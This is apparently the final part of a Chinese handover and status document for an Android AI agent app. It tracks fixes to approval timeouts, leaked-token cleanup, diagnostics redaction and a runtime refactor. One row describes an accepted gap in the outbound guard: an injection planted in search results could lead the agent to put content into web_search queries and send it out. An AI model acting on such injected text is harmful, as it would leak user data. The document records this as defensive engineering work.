| 审批卡 30 秒后「又弹一条」（2026-11-22 真机 2.4） | **已修，1.848 已出包** | 原 `awaitApprovalDecision` 是 `withTimeoutOrNull(...) ?: false`——**超时与用户点拒绝共用 `false`**。三处同时说错话：日志写「拒绝」（用户原话「我没点拒绝」）、界面文案说用户拒绝、模型收到「用户拒绝了你」于是换个工具再试 → **又弹一张卡**（真机上第二张是发送类，所以外发确认也一起抑制了）。修法：返回值改三态（`true` / `false` / **`null` = 无人回应**）→ `Consent.Decision.TimedOut` → `ToolExecutor` 独立分支（code=`approval_timeout`，文案 `DenyMessage.timedOut` 明说「这不是拒绝，也不是能力不可用」）；记账抽到 `core/agent/ApprovalTurn`（纯 JVM）：超时置位后本回合**不再弹卡**，连拒读屏 2 次时由 App 自己弹一句「这只是没给授权，与无障碍开关无关」——这句不能指望模型说，真机上模型把它解释成了「无障碍没生效」。判据：R03 14 条（B1/B3 期望改成 null）、consent 22 条（B11 五种裁决 + B13 null→TimedOut）、新 `run-approval-turn-verification.sh` 12 条。另修 `app_launch` 的 activity 名容错：模型给 `Settings$AccessibilitySettings`（少 `Activity` 后缀）→ 组件不存在 → `launch_error`；新增 `core/tool/ActivityTargets` 按 [原样, 补 `Activity`] 生成候选，短名只对 `Settings` 开头补 `com.android.settings.`，判据 8 条 |
| 跨应用审批浮层（P26） | **待真机** | 代码、判据（15+23 条）、编译、装机接线都过了；但模拟器没有模型，触发不了真实审批，所以「卡画在 QQ 上」「点完就地继续」「等 30 秒时 Agent 不自己往下走」三条只有真机能验。见 §5.13 |
| 11 条模板拼接正则（含 `$`）未静态覆盖 | **待审** | 新判据只能判字面量；`MemoryAutoCapture` / `ShellTool` / `LocalToolCallParser` 等处是运行时拼出来的正则，ICU 兼容性只能逐条人工看。见 §5.12 |
| 泄漏的 PAT（三个） | **仓库侧已清白；撤销只能用户做** | 三个 token 都只在会话里、或远端 URL 里出现过：`git log -S` 扫全历史 **0 命中**，工作区 `grep` 也干净。第三个今天已从 `.git/config` 的 remote URL 里摘掉（改存 `~/.git-credentials`，600 权限），`git remote -v` 与 `.git/config` 内已无 `ghp_` 前缀。**撤销只能在 GitHub 账号里做**：Settings → Developer settings → Personal access tokens → 逐条 Delete；删完在 GitHub 新建一个，写回 `~/.git-credentials`（格式 `https://x-access-token:<新token>@github.com`），否则下次 `git push` 会 403 |
| 桌宠真机验证 | **模拟器已过，真机未做** | 模拟器（API 30，`-accel off`）跑通 AUTO 5 项 + 端到端链路，见 §3.12；剩下的省电策略 / 键盘 / 磁贴 / ASR 时延仍需一台 API 31 真机 + 一台国产 ROM |
| 外发守卫的残余链条 | **已知且接受** | `web_search` 刻意不标脏（连续搜索会连环弹窗，用户必然无脑点允许），代价是「搜索结果里的注入 → 再用 web_search 把内容拼进 query」这条链仍在。取舍与边界见 `docs/ops/P0-落地-2026-11-18.md` §12.8 |
| 诊断包里的非凭据数据 | **已审计凭据，未审计其余** | 第十一轮只处理了 Key（含备用池、形状兜底）；工具**输出**、`shell_run` 的完整命令、文件路径是否也该一起脱敏，是下一个问题。见 §13.7 |
| `DiagnosticsExporter` 自身的 JVM 覆盖 | **仍为 0** | 判据已搬到 `DiagnosticsRedaction`（26 条 JUnit），但壳里的四条接线（日志/端点/崩溃现场/流水）只有静态断言（`run-backup-redaction` G6–G9）。要真测壳需要 Robolectric，项目没有 |
| 本地模型的工具调用解析 | **JVM 已覆盖，真机未测** | `LocalToolCallParserTest` 36 条 + 变异 P1–P10，修掉三个「看起来成功」的缺陷（见 §14）。但**真机上的解析率没有数据**——需要日志统计「解析失败 → 静默重试 → 成功/失败」三段比例，才知道这套宽容规则够不够 |
| 二维码的真机扫码 | **编码已验证，相机链路未测** | 编码侧有外部锚点：`QrFixtures`（python-qrcode 生成）+ 独立解码器，22 条断言 + 变异 Q1/Q3–Q10。修掉「第二份格式信息缺位 7」（冗余从可纠 3 位降到 2 位）。**没有真实相机数据**——对焦、透视、反光、污损下的识读率无法在沙箱证明。见 §15 |
| 单引号定界 + 内容含双引号 | **解析失败，已知边界** | `{'content': 'say "hi"'}` 无法在替换前判断哪个引号是定界符；猜错就是改内容。有断言钉住「失败」，而不是「给出一个带引号的错值」。见 §14.6 |
| P1 结构性重构（**2026-11-19 解冻**） | **七轮，四条不变量全 PASS** | 第一轮 `AgentRuntime` 并发原语（19 断言 + R1–R7）。第二轮收不变量 3（`TaskSpec` 必含 quota+consent，无默认值）+ 不变量 4 后半（`SubAgentRunner` 借 `runtime.withPermit("cloud")`、去 chunked），并落静态门禁 `scripts/qa/run-runtime-invariants-verification.sh`。第三轮三入口 loop 收口（不变量 1 / 2 的 D1a / 4 前半）。第四轮**执行权收口**：`RuntimeBoundAgentLoop` 在 `send` 内 `acquireTurn` + `finally close`，`TurnEventGate` 按代次过滤事件（开始类丢、收尾类留）；三入口各有 session（`ui:main` / `ui:pet` / `sub:<index>`），`stop()` 与「发送打断」都先 `runtime.cancel`。`RuntimeBoundAgentLoopTest` 9 条断言（runtime 组 28 条），变异 R8–R12，全量 73 条 CAUGHT；静态门禁 `14 通过 / 0 失败 / 1 待收口`（唯一 PENDING 仍是 D1b）。第五轮**先解阻塞**：`ChatViewModel` 上轮已顶格（3723 = 冻结上限，加一行就红），这轮按 3.1 惯例拆出 `ChatUiTypes` / `ToolGroupsFacade` / `ConnectionProbe`，压回 3413 并把基线同步下调；守卫新增 [G] 段钉「集合靠注入、写点唯一」（4 条 + 反向自检 4/4）。第六轮**工具装配收口**：52 个内联 `register(...)` + 20 项依赖接线搬进 `tools/ToolAssembler`（`ToolDeps` 显式依赖面），桌宠 5 个工具的分支同处可对照，技能工具走二阶段装配（`SkillExecutor` 需要已建好的表）；`ConfirmRequiredTool` 从 `pet/` 迁到 `tools/`（装配器不许反向依赖入口）。不变量 2 的 D1b 随之关闭，四条硬不变量**全部 PASS、零 PENDING**（`15 通过 / 0 失败 / 0 待收口`），`ChatViewModel` 3413 → 3253。第七轮**冷启动恢复单入口**：原来运行态对账与回合日志扫描是两条独立协程，自动续跑只等前者——「有写操作可能已生效」赶不上裁决，应用照样发「继续」，模型把同一件事做第二遍（用户的文件被写两次）。现在 `TurnJournal.recoveryFor(state)` 串行扫描 + 合成 `StartupRecovery`，`runStateReady` 一 complete 就代表两份证据都到齐；判定表新增 `UNKNOWN_WRITES` 一档（排在开关之后、熔断之前，且不覆盖更具体的启动提示），`StartupRecovery` 构造私有化、只能经 `build()` 造。守卫新增 [I] 段 5 条（扫描点唯一 / 合流点唯一 / build 真被调 / 开关先于写操作 / overrideNotice 只在那一档），harness 新增 I1–I5 + J1–J7（56 通过 / 0 失败），变异 10 条全 CAUGHT。**第八轮**偿还 `LoopDefaults` 单一真源（7 个纯常量进 `core/agent/LoopDefaults.kt`，两处引用同一常量，守卫 [F] 4 条钉住）。**还没做**：真机矩阵。见 `docs/ops/P0-落地-2026-11-18.md` §16–§21 |

**已定，不再挂在这里**（2026-11-17）：桌宠历史落盘（做了）、外发审批档位（每次问）、
真机机型（矩阵文档给了建议）。P1 冻结令已于 2026-11-19 解冻（见顶部与
`docs/architecture/P1-冻结令-2026-11-17.md`）。

---

## 7. 文档地图

| 想找什么 | 看这里 |
|---|---|
| 项目能力与文档索引 | [`README.md`](README.md) |
| 现状 · 路线图 · 踩坑记录 | `docs/architecture/AgentKit-现状与路线图-2026-10-16.md` |
| 架构为什么这么切 | `docs/architecture/AgentKit-架构方案-v2-2026-11-06.md` |
| **桌宠设计（下一步要做的事）** | [`docs/specs/desktop-pet-spec-v1.md`](docs/specs/desktop-pet-spec-v1.md) |
| 参考了谁、借了什么 | `docs/architecture/AgentKit-参照谱系-2026-11-05.md` |
| 开源项目机制调研 | `docs/research/10/11/12-*.md` |
| QA 怎么跑、门禁有哪几条 | `scripts/qa/gate.sh` 头部注释、`docs/ops/QA-GATE-CHAIN-HARDENING.md` |
| P1 四条硬不变量（grep 验收基线） | `scripts/qa/run-runtime-invariants-verification.sh`（PASS/PENDING 分层，当前 `21 通过 / 0 失败 / 0 待收口`，2026-11-28 实跑） |
| 沙箱网络 / GitHub 通道 | `docs/ops/沙箱网络与GitHub通道说明.md` |
| targetSdk 为什么是 28 / 升级那天要做什么 | [`docs/ops/targetSdk-升级清单.md`](docs/ops/targetSdk-升级清单.md) |

---

## 8. 一句话给接手的人

这个项目的规矩是**先看懂、再自己写，并且每一条改动都要能被验证**。
别急着加功能——先跑一遍 §1 的三条命令，确认基线是绿的，再动第一行代码。
